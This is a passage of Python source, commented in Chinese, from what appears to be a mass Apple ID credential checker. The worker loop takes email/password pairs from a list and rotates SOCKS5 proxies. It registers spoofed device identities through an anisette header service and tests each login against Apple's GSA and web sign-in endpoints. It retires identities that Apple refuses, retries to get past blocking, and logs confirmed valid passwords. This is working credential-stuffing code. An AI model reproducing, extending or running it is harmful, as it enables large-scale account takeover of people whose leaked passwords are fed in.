                'proc_cpu_cores': round((time.process_time() - proc_cpu_start) / elapsed, 3)
                                   if elapsed else 0,
                'ip_fail': results['ip_fail'],
                'ip_pool': pool_snapshot,
                'startup': startup_snapshot,
                'retried': results.get('retried', 0),
                'retry_waiting': task_queue.delayed_count(),
                'retry_delay_seconds': DELAYED_RETRY_SECONDS,
                'by_retry': results.get('by_retry') or {},
                'otp_hit': results.get('otp_hit', 0),
                'writer_cpu': round(time.thread_time() - wcpu0, 2),
                'main_cpu': round(time.thread_time() - main_cpu0, 2),
                'stats_merge': dict(stats_runtime),
                'scheduler': task_queue.snapshot(),
                'checkpoint': dict(results.get('checkpoint') or checkpoint),
                'result_queue': {
                    'size': result_events.qsize(),
                    'max': result_queue_max,
                },
                'source_read': ({
                    'mode': source_mode,
                    'row_start': max(0, int(args.offset)),
                    'row_count': row_count,
                    'seek_offset': source_reader.last_seek_offset,
                    'bytes': source_reader.last_read_bytes,
                    'end_offset': source_reader.last_end_offset,
                } if source_reader is not None else (
                    dict(byte_state, mode=source_mode,
                         progress=(round(
                             max(0, byte_state['actual_next_line_offset']
                                 - byte_state['range_start']) /
                             max(1, byte_state['range_end']
                                 - byte_state['range_start']) * 100, 2)))
                    if byte_mode else {
                        'mode': source_mode, 'row_count': row_count,
                    })),
                'otp_fetch': results.get('otp_fetch', 0),
                'device_ready': device_registered,  # 兼容旧页面/旧汇总器
                'device_registered': device_registered,
                'device_registered_scope': 'process',
                'device_in_use': device_in_use,
                'device_registering': device_registering,
                'device_retired': results.get('device_retired', 0),
                'register_errors': register_errors,
                'register_error_types': register_error_types,
                'seg': {k: (round(sorted(v)[len(v)//2],1) if v else None)
                        for k, v in (results.get('seg') or {}).items()},
                'by_status': by_status,
                'by_web': results.get('by_web') or {},
                'cross': results.get('cross') or {},
                'by_method': results.get('by_method') or {},
                'p50': cached['p50'],
                'p90': cached['p90'],
                'latency_hist': latency_hist,
                'sample_count': len(samples),
                'recent': recent,
                'worker_stages': worker_stages,
            }
            try:
                atomic_json_replace(path, payload)
            except OSError:
                pass
            if elapsed - stage_log_last >= 5.0:
                stage_log_last = elapsed
                try:
                    with open(stage_log_path, 'a', encoding='utf-8') as handle:
                        handle.write(json.dumps({
                            'at': time.strftime('%Y-%m-%dT%H:%M:%S'),
                            'elapsed': round(elapsed, 1), 'done': done,
                            'rate': payload['rate'], 'per_hour': payload['per_hour'],
                            'worker_stages': worker_stages,
                        }, ensure_ascii=False) + '\n')
                except OSError:
                    pass
            stop.wait(1.0)

    def startup_heartbeat():
        """Publish a lightweight startup frame until the first result exists."""
        while not stop.is_set() and not first_result.is_set():
            with startup_runtime_lock:
                runtime = dict(startup_runtime)
            with device_pool_cv:
                ready = int(device_inventory['ready'])
                registering = int(device_inventory['registering'])
            pool = ip_pool.snapshot() if ip_pool is not None else {}
            workers_started = int(runtime['workers_started'])
            threads_created = int(runtime['threads_created'])
            accounts_claimed = int(runtime['accounts_claimed'])
            header_ready = int(runtime['public_header_ready'])
            header_waiting = int(runtime['public_header_waiting'])
            if workers_started:
                phase = 'public_header'
                message = (f'正在获取公共头（就绪 {header_ready}/'
                           f'{workers_started}，并发上限 {anisette_limit}）')
            else:
                phase = 'device_register'
                message = f'代理池就绪，正在分配设备（{ready}/{active_workers}）'
            snapshot = dict(
                startup_state, phase=phase, message=message,
                elapsed=round(time.monotonic() - startup_started, 1),
                device_loaded=loaded_devices, device_ready=ready,
                device_target=active_workers, device_registering=registering,
                workers_started=workers_started,
                threads_created=threads_created,
                accounts_claimed=accounts_claimed,
                business_inflight=max(0, accounts_claimed),
                public_header_waiting=header_waiting,
                public_header_ready=header_ready,
                public_header_retries=results.get('public_header_retries', 0),
                public_header_limit=anisette_limit,
                proxy_fetched=int(pool.get('fetched') or 0),
                proxy_available=int(pool.get('available') or 0),
                proxy_api_calls=int(pool.get('api_calls') or 0))
            try:
                write_startup_live(
                    args.live, snapshot,
                    total=(int(byte_state.get('discovered_valid') or 0)
                           if byte_mode else row_count), threads=args.threads,
                    accounts=args.accounts, elapsed=snapshot['elapsed'])
            except OSError:
                pass
            first_result.wait(0.5)

    def register_worker_device(tid):
        """Let the business thread create and keep its own missing device.

        Persisted slots are already partitioned by run_mp.  When this process
        has no idle assigned slot, the waiting business thread reserves the
        next process-local slot, registers it with its own SOCKS5 route, marks
        it ready, and keeps the lease until its task loop ends.  The account
        queue is untouched until the registered public header is available.
        """
        if args.no_register or stop.is_set() or pending_task_count() <= 0:
            return None
        owner = int(tid)
        with device_pool_cv:
            device_inventory['registering'] += 1
        lease = device_pool.reserve_new_worker_slot()
        slot = lease.slot
        profile = device_profile(device_pool, slot) if not args.no_fix_os else None
        with lock:
            results['device_registering'].add(slot)
        failures = 0
        success = False
        proxy = None
        proxy_exp = 0.0
        try:
            while not stop.is_set() and pending_task_count() > 0:
                # A timed-out provider call may still have atomically persisted
                # a complete identity, so always inspect the same reserved slot.
                if device_pool.inspect(slot).get('state') == 'ready':
                    device_pool.mark_worker_slot_ready(slot)
                    success = True
                    break
                if args.anisette_proxy:
                    if ip_pool is not None:
                        proxy, proxy_exp = ip_pool.acquire(
                            owner, wait=max(1.0, float(args.register_timeout)))
                    elif proxy is None:
                        proxy = (fetch_one_ip(args.api) if args.no_precheck
                                 else fetch_usable_ip(args.api, args.precheck_timeout))
                        proxy_exp = (time.monotonic() + args.ip_ttl
                                     if proxy else 0.0)
                    if not proxy:
                        with lock:
                            results['register_errors'] += 1
                            kinds = results['register_error_types']
                            kinds['no_proxy'] = kinds.get('no_proxy', 0) + 1
                        failures += 1
                        stop.wait(min(8.0, 0.25 * (2 ** min(failures, 5))))
                        continue
                try:
                    info = _shared_device_info(
                        device_pool, profile, info_cache, info_gate,
                        max(1.0, float(args.register_timeout)), proxy=proxy,
                        provider_direct=proxy is None)
                    device_pool.fetch_headers(
                        slot, info, max(1.0, float(args.register_timeout)),
                        registered=False, proxy=proxy,
                        provider_direct=proxy is None)
                    device_pool.mark_worker_slot_ready(slot)
                    if ip_pool is not None and proxy:
                        ip_pool.release(owner, proxy, proxy_exp, healthy=True)
                    proxy = None
                    success = True
                    break
                except Exception as exc:                       # noqa: BLE001
                    if ip_pool is not None and proxy:
                        ip_pool.release(owner, proxy, proxy_exp, healthy=False)
                    proxy = None
                    stage = str(getattr(exc, 'stage', '') or type(exc).__name__)
                    http = int(getattr(exc, 'http', 0) or 0)
                    reason = f'{stage}:HTTP{http}' if http else stage
                    with lock:
                        results['register_errors'] += 1
                        kinds = results['register_error_types']
                        kinds[reason] = kinds.get(reason, 0) + 1
                    failures += 1
                    stop.wait(min(8.0, 0.25 * (2 ** min(failures, 5)))
                              + random.uniform(0.0, 0.25))
        finally:
            if ip_pool is not None and proxy:
                ip_pool.release(owner, proxy, proxy_exp, healthy=False)
            with lock:
                results['device_registering'].discard(slot)
                if success:
                    results['device_ready'].add(slot)
            with device_pool_cv:
                device_inventory['registering'] -= 1
                if success:
                    device_inventory['ready'] += 1
                device_pool_cv.notify_all()
        if success:
            return lease
        lease.close()
        return None

    def worker(tid):
        if pending_task_count() <= 0:
            return
        # ---- 1) 设备：先拿本进程已分配设备，拿不到就由本线程注册 ----
        mark_worker_stage(tid, 'device')
        boot = {}
        _b0 = time.thread_time()
        pool = device_pool
        slot_lease = pool.acquire_ready_worker_slot()
        if slot_lease is None:
            slot_lease = register_worker_device(tid)
        if slot_lease is None:
            return
        slot = slot_lease.slot
        with lock:
            worker_leases[tid] = slot_lease
            results['device_in_use'].add(slot)
            results['workers_started'] += 1
        with startup_runtime_lock:
            startup_runtime['workers_started'] += 1
        boot['pool_ctor'] = (time.thread_time() - _b0) * 1000
        _b0 = time.thread_time()
        profile = device_profile(pool, slot) if not args.no_fix_os else None
        boot['profile'] = (time.thread_time() - _b0) * 1000

        # ---- 2) 设备就绪后再领业务 IP，避免等待设备时把短 TTL IP 放过期 ----
        proxy = None
        if ip_pool is None:
            # 非池模式：线程自取一条，全程复用
            if args.no_precheck:
                for _ in range(8):
                    proxy = fetch_one_ip(args.api)
                    if proxy:
                        break
                    time.sleep(0.5)
            else:
                proxy = fetch_usable_ip(args.api, args.precheck_timeout)
            if not proxy:
                with lock:
                    results['ip_fail'] += 1
                return

        def acquire_anisette_route(wait):
            """注册/公共头都用线程自己的代理；池模式失败后可换下一条。"""
            nonlocal proxy
            if not args.anisette_proxy:
                return None, 0.0
            if ip_pool is not None:
                return ip_pool.acquire(tid, wait=max(0.0, min(60.0, wait)))
            if proxy is None:
                proxy = (fetch_one_ip(args.api) if args.no_precheck
                         else fetch_usable_ip(args.api, args.precheck_timeout))
            return proxy, time.monotonic() + args.ip_ttl if proxy else 0.0

        def release_anisette_route(route, expires, healthy):
            nonlocal proxy
            if ip_pool is not None:
                ip_pool.release(tid, route, expires, healthy=healthy)
            elif route and not healthy:
                proxy = None

        # 设备已经由生产者注册完成；业务线程只准备进程共享的客户端信息。
        mark_worker_stage(tid, 'device_info')
        _info_cpu = 0.0
        _w0 = time.perf_counter()
        info = None
        setup_failures = 0
        while not stop.is_set():
            reg_proxy, reg_exp = acquire_anisette_route(args.register_timeout)
            if args.anisette_proxy and not reg_proxy:
                setup_failures += 1
                delay = (min(8.0, 0.25 * (2 ** min(setup_failures, 5)))
                         + random.uniform(0.0, 0.25))
                stop.wait(delay)
                continue
            try:
                _b0 = time.thread_time()
                info = _shared_device_info(
                    pool, profile, info_cache, info_gate,
                    args.register_timeout, proxy=reg_proxy,
                    provider_direct=reg_proxy is None)
                _info_cpu += (time.thread_time() - _b0) * 1000
                release_anisette_route(reg_proxy, reg_exp, True)
                break
            except Exception as exc:                           # noqa: BLE001
                release_anisette_route(reg_proxy, reg_exp, False)
                setup_failures += 1
                delay = (min(8.0, 0.25 * (2 ** min(setup_failures, 5)))
                         + random.uniform(0.0, 0.25))
                stop.wait(delay)
        if info is None:
            return
        boot['info'] = _info_cpu
        boot['register_cpu'] = 0.0
        boot['register_wall'] = (time.perf_counter() - _w0) * 1000
        # ---- 2.5) 公共头客户端：建一次，之后只发 POST ----
        # 直连时复用 Client；代理模式每次刷新公共头都用当前线程正在使用的
        # 代理，避免把一个 60 秒代理固定缓存到整个长任务。
        _b0 = time.thread_time()
        cached_client = None
        startup_header_pending = False
        startup_header_ready = False
        if not args.no_client_cache and not args.anisette_proxy:
            from fastcheck.protocols.anisette_v3 import Client
            cached_client = Client(
                'https://new.ani.sidestore.io',
                timeout=args.anisette_timeout,
                store=pool.store(slot, registered=True),
                client_info=dict(info),
                provider_direct=True)
            cached_client.deadline = time.monotonic() + args.anisette_timeout
        boot['client_ctor'] = (time.thread_time() - _b0) * 1000

        def fetch_otp():
            """两条路径都必须过同一个并发闸门，否则 anisette-workers 形同虚设。

            注意：给 anisette 传了 client_info 之后，它就不再回传
            X-MMe-Client-Info；必须把 profile 里的型号补回 identity，
            否则 gs.check 会带着空的设备头去打 Apple。
            """
            nonlocal startup_header_pending, startup_header_ready
            if not startup_header_ready and not startup_header_pending:
                startup_header_pending = True
                with lock:
                    results['public_header_waiting'] += 1
                with startup_runtime_lock:
                    startup_runtime['public_header_waiting'] += 1
            try:
                if cached_client is not None:
                    with anisette_gate:
                        # 同一个配置值，每个工作线程拥有独立 deadline。
                        cached_client.deadline = (time.monotonic()
                                                  + max(1.0, args.anisette_timeout))
                        raw = cached_client.headers()
                else:
                    with anisette_gate:
                        raw = pool.fetch_headers(
                            slot, info, max(1.0, args.anisette_timeout), registered=True,
                            proxy=proxy if args.anisette_proxy else None,
                            provider_direct=not args.anisette_proxy)
            except BaseException:
                # 只淘汰当前线程失败的 SOCKS5 路由。外层循环会为同一
                # 线程重新拿代理、重新取公共头，而且尚未消费任何账号。
                with lock:
                    results['public_header_retries'] += 1
                if startup_header_pending:
                    startup_header_pending = False
                    with lock:
                        results['public_header_waiting'] = max(
                            0, results['public_header_waiting'] - 1)
                    with startup_runtime_lock:
                        startup_runtime['public_header_waiting'] = max(
                            0, startup_runtime['public_header_waiting'] - 1)
                raise
            if startup_header_pending:
                startup_header_pending = False
                with lock:
                    results['public_header_waiting'] = max(
                        0, results['public_header_waiting'] - 1)
                    if not startup_header_ready:
                        results['public_header_ready'] += 1
                with startup_runtime_lock:
                    startup_runtime['public_header_waiting'] = max(
                        0, startup_runtime['public_header_waiting'] - 1)
                    if not startup_header_ready:
                        startup_runtime['public_header_ready'] += 1
                startup_header_ready = True
                first_public_header.set()
            from fastcheck.device_profiles import apply_profile_headers
            return apply_profile_headers(raw, profile)

        # ---- 3) 循环验证：每 per_ip 条换 IP，每 otp_reuse 条换公共头 ----
        with lock:
            bag = results.setdefault('boot_segments', {})
            for k, v in boot.items():
                bag.setdefault(k, []).append(v)
        cpu_start = time.thread_time()
        mine = 0
        device_exhausted = False

        def consume_current_device():
            """Charge one completed GSA account to this worker's device once."""
            nonlocal device_exhausted
            if pool.consume_worker_slot(slot, args.device_max_uses):
                device_headers.invalidate(slot)
                with lock:
                    results['device_retired'] += 1
                    results['device_ready'].discard(slot)
                    results['device_in_use'].discard(slot)
                with device_pool_cv:
                    device_inventory['ready'] = max(
                        0, device_inventory['ready'] - 1)
                    device_pool_cv.notify_all()
                device_exhausted = True

        def retire_current_device():
            """Delete the current registered identity after an explicit environment refusal."""
            nonlocal device_exhausted
            if pool.consume_worker_slot(slot, 1):
                device_headers.invalidate(slot)
                with lock:
                    results['device_retired'] += 1
                    results['device_ready'].discard(slot)
                    results['device_in_use'].discard(slot)
                with device_pool_cv:
                    device_inventory['ready'] = max(
                        0, device_inventory['ready'] - 1)
                    device_pool_cv.notify_all()
            device_exhausted = True

        while not stop.is_set():
            ready_wait = task_queue.ready_wait()
            if ready_wait is None:
                break
            if ready_wait > 0:
                mark_worker_stage(tid, 'retry_backoff')
                stop.wait(min(0.5, ready_wait))
                continue
            # 池模式每轮重新领一条；非池模式保留线程启动时取得的固定代理。
            proxy_exp = 0.0
            t_ip = time.perf_counter()
            if ip_pool is not None:
                mark_worker_stage(tid, 'proxy_acquire')
                proxy, proxy_exp = ip_pool.acquire(tid, wait=60.0)
            elif proxy is None:
                mark_worker_stage(tid, 'proxy_acquire')
                proxy = (fetch_one_ip(args.api) if args.no_precheck
                         else fetch_usable_ip(args.api, args.precheck_timeout))
            ip_ms = (time.perf_counter() - t_ip) * 1000
            if proxy is None:
                with lock:
                    results['ip_fail'] += 1
                # 代理池短暂断货不能消费账号；保留共享队列等待补池。
                pending = pending_task_count()
                if not wait_for_proxy_when_tasks_remain(pending, stop.is_set()):
                    break
                stop.wait(0.5 + random.uniform(0.0, 0.5))
                continue
            served = ok_count = 0
            proxy_failed = False
            t_prev_end = time.perf_counter()      # 上一轮记录完的时刻
            while served < args.per_ip and not stop.is_set():
                t_loop = time.perf_counter()
                gap_ms = (t_loop - t_prev_end) * 1000   # 轮与轮之间的空档
                ready_wait = task_queue.ready_wait()
                if ready_wait is None:
                    break
                if ready_wait > 0:
                    break
                t_otp = time.perf_counter()
                c0_otp = time.thread_time()
                otp_cpu = chk_cpu = 0.0
                otp_metric = None
                # 先确保设备公共头可用，再领取账号。公共头故障只影响线程，
                # 不得生成账号结果或从队列移除账号。
                try:
                    mark_worker_stage(tid, 'header_cache')
                    identity = device_headers.take(slot, args.otp_reuse)
                    if identity is None:
                        mark_worker_stage(tid, 'header_fetch')
                        identity = fetch_otp()
                        device_headers.bind_used(
                            slot, identity,
                            max(10.0, min(60.0, float(args.ip_ttl))),
                            args.otp_reuse)
                        otp_metric = 'fetch'
                    else:
                        otp_metric = 'hit'
                except Exception as exc:                           # noqa: BLE001
                    with lock:
                        kinds = results['register_error_types']
                        key = f'public_header:{type(exc).__name__}'
                        kinds[key] = kinds.get(key, 0) + 1
                    device_headers.invalidate(slot)
                    if args.anisette_proxy:
                        proxy_failed = True
                        break
                    mark_worker_stage(tid, 'retry_backoff')
                    stop.wait(anisette_retry_delay(0))
                    continue
                otp_ms = (time.perf_counter() - t_otp) * 1000
                otp_cpu = (time.thread_time() - c0_otp) * 1000
                mark_worker_stage(tid, 'account_queue')
                task, retry_context, was_retry = take_task()
                if task is None:
                    break
                if not was_retry:
                    with lock:
                        results['accounts_claimed'] += 1
                    with startup_runtime_lock:
                        startup_runtime['accounts_claimed'] += 1
                source_row_id, email, password = task[:3]
                source_meta = task[3] if len(task) > 3 else None
                if (source_meta is not None and
                        (source_meta.get('kind') != 'valid'
                         or source_meta.get('existing'))):
                    ledger_row = {
                        key: source_meta.get(key) for key in (
                            'line_start_offset', 'next_line_start', 'kind',
                            'content_bytes', 'preview', 'detail')
                    }
                    if source_meta.get('kind') == 'valid':
                        ledger_row['result'] = {
                            'email': email, 'password': password,
                            'status': 'replayed_existing'}
                    publish_result_event({
                        '_control': True, 'row': {}, 'line': '',
                        'ledger_row': ledger_row,
                    })
                    mark_worker_stage(tid, 'idle')
                    continue
                context = retry_context or {}
                dedupe_owner = str(context.get('dedupe_owner') or
                                   f'{os.getpid()}:{args.out}:{source_row_id}')
                winner = None
                if success_registry is not None:
                    try:
                        claim = success_registry.claim(email, dedupe_owner)
                        if claim.get('state') == 'successful':
                            winner = claim
                    except Exception:                              # noqa: BLE001
                        winner = None
                if winner is not None:
                    # Another thread/process already proved one password for
                    # this e-mail.  Persist a terminal row without another
                    # Apple request; physical source deletion waits for exit.
                    row = {
                        'source_row_id': source_row_id, 'tid': tid, 'slot': slot,
                        'email': email, 'status': 'duplicate_skipped',
                        'raw_status': 'duplicate_skipped',
                        'final': 'duplicate_skipped', 'overridden': False,
                        'detail': '同邮箱已有密码验证成功，本行已跳过',
                        'winner_source_row_id': winner['source_row_id'],
                        'ms': 0.0, 'thread_cpu_ms': 0.0,
                        'attempts': 0, 'web_attempts': 0,
                    }
                    line = json.dumps(row, ensure_ascii=False)
                    ledger_row = dict(row, password='')
                    if source_meta is not None:
                        ledger_row = {
                            key: source_meta.get(key) for key in (
                                'line_start_offset', 'next_line_start', 'kind',
                                'content_bytes', 'preview', 'detail')
                        }
                        ledger_row['result'] = dict(row, password='')
                    publish_result_event({
                        'row': row, 'line': line, 'ledger_row': ledger_row,
                        'final_status': 'duplicate_skipped',
                        'raw_status': 'duplicate_skipped',
                        'thread_cpu': 0.0, 'chk_cpu': 0.0,
                        'bucket_cpu': 0.0, 'otp_cpu': 0.0, 'tail_cpu': 0.0,
                        'gap_ms': gap_ms, 'loop_ms': 0.0,
                        'ip_ms': ip_ms, 'otp_ms': otp_ms, 'chk_ms': 0.0,
                        'otp_metric': otp_metric, 'attempts': 0,
                        'web_attempts': 0, 'retry_reason': '',
                        'web_method': None, 'web_status': None,
                        'web_http': None, 'gsa_status': 'duplicate_skipped',
                        'elapsed': 0.0,
                    })
                    mine += 1
                    t_prev_end = time.perf_counter()
                    mark_worker_stage(tid, 'idle')
                    continue
                proxy_entries = list(context.get('proxy_entries') or [])
                entry = _proxy_host(proxy)
                if entry and (was_retry or not proxy_entries):
                    proxy_entries.append(entry)
                retry_ip_ms = list(context.get('retry_ip_ms') or [])
                if was_retry:
                    retry_ip_ms.append(round(ip_ms, 1))
                t0 = float(context.get('started_at') or time.perf_counter())
                cpu0 = time.thread_time()
                previous_cpu_ms = float(context.get('thread_cpu_ms') or 0.0)
                retry_phase, attempts, web_attempts = retry_attempt_state(context)
                web_resume = retry_phase == 'web'
                # GSA and Web each own their full retry budget.  Resuming a
                # deferred Web check must not consume another GSA attempt.
                retry_reason = str(context.get('retry_reason') or '')
                attempt_ms = list(context.get('attempt_ms') or [])
                attempt_details = list(context.get('attempt_details') or [])[-15:]
                device_consumed = bool(context.get('device_consumed'))
                device_meta = dict(context.get('device_meta') or {})
                ip_wait_none = False             # 重试里是否因为「等不到 IP」而中断
                gsa_started = False
                deferred_retry = False
                probe_status = None
                classification_dirty = False
                if web_resume:
                    # A previous GSA au=repair result already proved that only
                    # the Web refinement remains.  Keep that verdict and go
                    # straight to Web; do not spend another GSA attempt.
                    result = dict(context.get('gsa_result') or {})
                    probe_status = str(context.get('gsa_status') or 'need_2fa')
                    chk_ms = float(context.get('chk_ms') or 0.0)
                    chk_cpu = 0.0
                else:
                    try:
                        t_chk = time.perf_counter()
                        c0_chk = time.thread_time()
                        # 每次领取只发一次校验。链路/环境异常进入共享延迟
                        # 队列，不再让当前 OS 线程原地睡眠或连续重试。
                        per_hop = max(1.0, float(args.timeout))
                        _a0 = time.perf_counter()
                        gsa_started = True
                        mark_worker_stage(tid, 'apple_check')
                        result = gs.check(email, password, proxy,
                                          timeout=per_hop,
                                          retries=0, identity=identity)
                        result.update(request_device_metadata(identity))
                        attempt_ms.append(round((time.perf_counter() - _a0) * 1000, 1))
                        probe_status = refine_status(result, result_bucket(result))
                        kind, why = retry_kind(result, probe_status)
                        attempt_details.append(attempt_debug_record(
                            result, attempts, kind, why,
                            attempt_ms[-1] if attempt_ms else None))
                        if kind == RETRY_DEVICE:
                            retire_current_device()
                        if kind is not None:
                            proxy_failed = True
                        chk_ms = (time.perf_counter() - t_chk) * 1000
                        chk_cpu = (time.thread_time() - c0_chk) * 1000
                        if (kind is not None and attempts <= args.retry
                                and not stop.is_set()):
                            retry_reason = why
                            if kind in (RETRY_ENV, RETRY_DEVICE):
                                device_headers.invalidate(slot)
                            proxy_failed = True
                            context = {
                                'retry_phase': 'gsa', 'attempts': attempts,
                                'retry_reason': retry_reason,
                                'attempt_ms': attempt_ms,
                                'attempt_details': attempt_details,
                                'retry_ip_ms': retry_ip_ms,
                                'proxy_entries': proxy_entries,
                                'started_at': t0,
                                'thread_cpu_ms': (previous_cpu_ms
                                                  + (time.thread_time() - cpu0) * 1000),
                            }
                            task_queue.defer(task, context,
                                             DELAYED_RETRY_SECONDS)
                            deferred_retry = True
                        elif kind is not None and attempts > args.retry:
                            retry_reason = why
                            finalize_retry_exhausted(result)
                            classification_dirty = True
                    except Exception as exc:                        # noqa: BLE001
                        otp_ms = chk_ms = 0.0
                        otp_cpu = chk_cpu = 0.0
                        if gsa_started:
                            attempt_ms.append(round(
                                (time.perf_counter() - _a0) * 1000, 1))
                        result = local_exception_result(exc)
                        failure_kind, failure_why = retry_kind(result, 'timeout')
                        attempt_details.append(attempt_debug_record(
                            result, attempts, failure_kind, failure_why,
                            attempt_ms[-1] if attempt_ms else None))
                        # 本地链路异常也进同一个 3 秒延迟队列；任意空闲
                        # 线程都可接手，当前线程立即去领其他账号。
                        if (result.get('status') == 'timeout'
                                and attempts <= args.retry
                                and not stop.is_set()):
                            device_headers.invalidate(slot)
                            used_proxy = local_exception_used_proxy(
                                gsa_started, args.anisette_proxy)
                            if used_proxy:
                                proxy_failed = True
                            retry_reason = 'local_http=0'
                            context = {
                                'retry_phase': 'gsa', 'attempts': attempts,
                                'retry_reason': retry_reason,
                                'attempt_ms': attempt_ms,
                                'attempt_details': attempt_details,
                                'retry_ip_ms': retry_ip_ms,
                                'proxy_entries': proxy_entries,
                                'started_at': t0,
                                'thread_cpu_ms': (previous_cpu_ms
                                                  + (time.thread_time() - cpu0) * 1000),
                            }
                            task_queue.defer(task, context,
                                             DELAYED_RETRY_SECONDS)
                            deferred_retry = True
                if deferred_retry:
                    # 不写结果、不增加 done；立即退出当前坏代理会话，
                    # 外层重新领代理后继续正常账号。
                    break
                elapsed = (time.perf_counter() - t0) * 1000
                thread_cpu = previous_cpu_ms + (time.thread_time() - cpu0) * 1000
                c0_tail = time.thread_time()
                raw_status = str(result.get('status') or 'error')
                # The normal path already classified this response above for
                # retry routing.  Reuse it instead of running Apple reason
                # matching twice.  Retry exhaustion mutates the result and
                # exceptions create a new result, so only those paths redo it.
                status = (probe_status if probe_status is not None
                          and not classification_dirty else
                          refine_status(result, result_bucket(result)))
                bucket_cpu = (time.thread_time() - c0_tail) * 1000
                try:
                    got_http = int(result.get('http') or 0)
                except (TypeError, ValueError):
                    got_http = 0
                if got_http:
                    ok_count += 1
                web = {}
                web_status = web_ec = None
                web_detail = ''
                web_method = None
                web_auth = ''
                web_proxy_rotations = int(context.get('web_proxy_rotations') or 0)
                web_rotation_exhausted = False
                web_ms = float(context.get('web_ms') or 0.0)
                final_status = status
                overridden = False
                # 默认采用 GSA/SPD；勾选 Web 后复核 secondaryAuth/repair。
                # 保留原始 GSA 证据，执行 Web 后最终采用 Web 结论。
                auth_type = str(result.get('auth_type') or '').strip().casefold()
                debug_web_reference = (
                    os.environ.get('GSA_SPD_DEBUG_VERIFY') == '1'
                    and result.get('password_verified') is True
                    and status in ('valid', 'need_2fa'))
                wants_web = needs_secondary_web_verification(
                    status, auth_type, bool(args.verify_web), web_resume,
                    spd_decided=(result.get('gsa_spd_decided') is True),
                    debug_verify=debug_web_reference)
                if wants_web:
                    from fastcheck.protocols import idmsa
                    wt0, wc0 = time.perf_counter(), time.thread_time()
                    web_trace = {}
                    def remember_web_trace(entry):
                        if not isinstance(entry, dict):
                            return
                        stage = str(entry.get('stage') or '')
                        if stage in ('init', 'complete'):
                            web_trace[stage] = {
                                'http': entry.get('http'),
                                'auth_type': entry.get('auth_type'),
                            }

                    web_attempts += 1
                    try:
                        web = idmsa.check(email, password, proxy,
                                          timeout=args.web_timeout, retries=0,
                                          trace=remember_web_trace)
                        web_ec = web.get('apple_ec')
                        web_status = classify_web(web, web_trace)
                        web_detail = str(web.get('detail') or '')[:120]
                    except Exception as exc:                        # noqa: BLE001
                        web = {}
                        local_web = local_exception_result(exc)
                        web_status = ('web_timeout'
                                      if local_web.get('status') == 'timeout'
                                      else 'web_error')
                        web_detail = type(exc).__name__
                    web_ms += (time.perf_counter() - wt0) * 1000
                    thread_cpu += (time.thread_time() - wc0) * 1000
                    elapsed = (time.perf_counter() - t0) * 1000
                    web_auth = web_auth_type(web, web_trace)
                    web_method = classify_web_method(web, web_trace)
                    if web_retryable(web_status):
                        proxy_failed = True
                        retry_reason = f'web:{web_status}'
                        if should_defer_web_retry(
                                web_status, web_attempts, args.retry,
                                stop.is_set()):
                            # One Web attempt per queue visit.  The account
                            # waits three seconds without occupying this OS
                            # thread, and any free worker resumes Web directly.
                            web_proxy_rotations += 1
                            if not device_consumed:
                                device_meta = pool.worker_slot_result_metadata(slot)
                                consume_current_device()
                                device_consumed = True
                            context = {
                                'retry_phase': 'web',
                                'attempts': attempts,
                                'retry_reason': retry_reason,
                                'attempt_ms': attempt_ms,
                                'attempt_details': attempt_details,
                                'retry_ip_ms': retry_ip_ms,
                                'proxy_entries': proxy_entries,
                                'started_at': t0,
                                'thread_cpu_ms': thread_cpu,
                                'gsa_result': dict(result),
                                'gsa_status': status,
                                'chk_ms': chk_ms,
                                'web_attempts': web_attempts,
                                'web_proxy_rotations': web_proxy_rotations,
                                'web_ms': web_ms,
                                'device_consumed': True,
                                'device_meta': device_meta,
                            }
                            task_queue.defer(task, context,
                                             DELAYED_RETRY_SECONDS)
                            deferred_retry = True
                        else:
                            web_rotation_exhausted = True
                    # Web 已执行则以其结论为最终结果（sa/non-sa 为密码正确）。
                    # Web 链路失败仍保留 timeout/error，不冒充账号业务状态。
                    final_status = refine_repair_web_status(
                        status, web, web_trace,
                        required=True,
                        web_status=web_status)
                    overridden = final_status != status
                if deferred_retry:
                    break
                success_registered = False
                if final_status == 'valid' and success_registry is not None:
                    try:
                        success_registered = success_registry.mark_success(
                            email, source_row_id, password, dedupe_owner)
                    except Exception:                              # noqa: BLE001
                        success_registered = False
                        try:
                            success_registry.release(email, dedupe_owner)
                        except Exception:                          # noqa: BLE001
                            pass
                elif success_registry is not None:
                    try:
                        success_registry.release(email, dedupe_owner)
                    except Exception:                              # noqa: BLE001
                        pass
                device_meta = (device_meta or
                               pool.worker_slot_result_metadata(slot))
                proxy_entries, proxy_changed, proxy_change_count = \
                    proxy_entry_metrics(proxy_entries)
                row = {'source_row_id': source_row_id,
                       'tid': tid, 'slot': slot, 'email': email,
                       **device_meta,
                       'device_limit': max(0, int(args.device_max_uses or 0)),
                       'raw_status': raw_status,
                       'stage': result_stage(result),
                       'device_model': result.get('device_model'),
                       'device_os_version': result.get('device_os_version'),
                       'proxy': _proxy_host(proxy),
                       'status': final_status, 'gsa_status': status,
                       'final': final_status,
                       'overridden': overridden,
                       'ec': result.get('apple_ec'),
                       'spd_bytes': result.get('spd_bytes'),
                       'spd_capture': result.get('spd_capture'),
                       'spd_facts': result.get('spd_facts'),
                       'spd_rule': result.get('spd_rule'),
                       'account_two_factor_status': result.get('account_two_factor_status'),
                       'gsa_auth_type': result.get('auth_type'),
                       'gsa_au': result.get('gsa_au'),
                       'gsa_au_state': result.get('gsa_au_state'),
                       'gsa_au_events': result.get('gsa_au_events'),
                       'spd_ut': (result.get('spd_facts') or {}).get('ut'),
                       'spd_authmode': (result.get('spd_facts') or {}).get('authmode'),
                       'detail': str(result.get('apple_message')
                                     or result.get('detail') or '')[:160],
                       'http': result.get('http'), 'ms': round(elapsed, 1),
                       'thread_cpu_ms': round(thread_cpu, 2),
                       'attempts': attempts, 'retry_reason': retry_reason,
                       'attempt_ms': attempt_ms,
                       'attempt_details': attempt_details,
                       'retry_ip_ms': retry_ip_ms, 'ip_wait_none': ip_wait_none,
                       'proxy_entries': proxy_entries,
                       'proxy_changed': proxy_changed,
                       'proxy_change_count': proxy_change_count,
                       'ip_ms': round(ip_ms, 1), 'otp_ms': round(otp_ms, 1),
                       'chk_ms': round(chk_ms, 1), 'gap_ms': round(gap_ms, 2),
                       'web_status': web_status, 'web_ec': web_ec,
                       'web_detail': web_detail, 'web_method': web_method,
                       'web_auth_type': web_auth,
                       'debug_web_reference': debug_web_reference,
                       'web_attempts': web_attempts,
                       'web_proxy_rotations': web_proxy_rotations,
                       'web_rotation_exhausted': web_rotation_exhausted,
                       'web_ms': round(web_ms, 1),
                       'success_registered': success_registered,
                       'dedupe_owner': dedupe_owner}
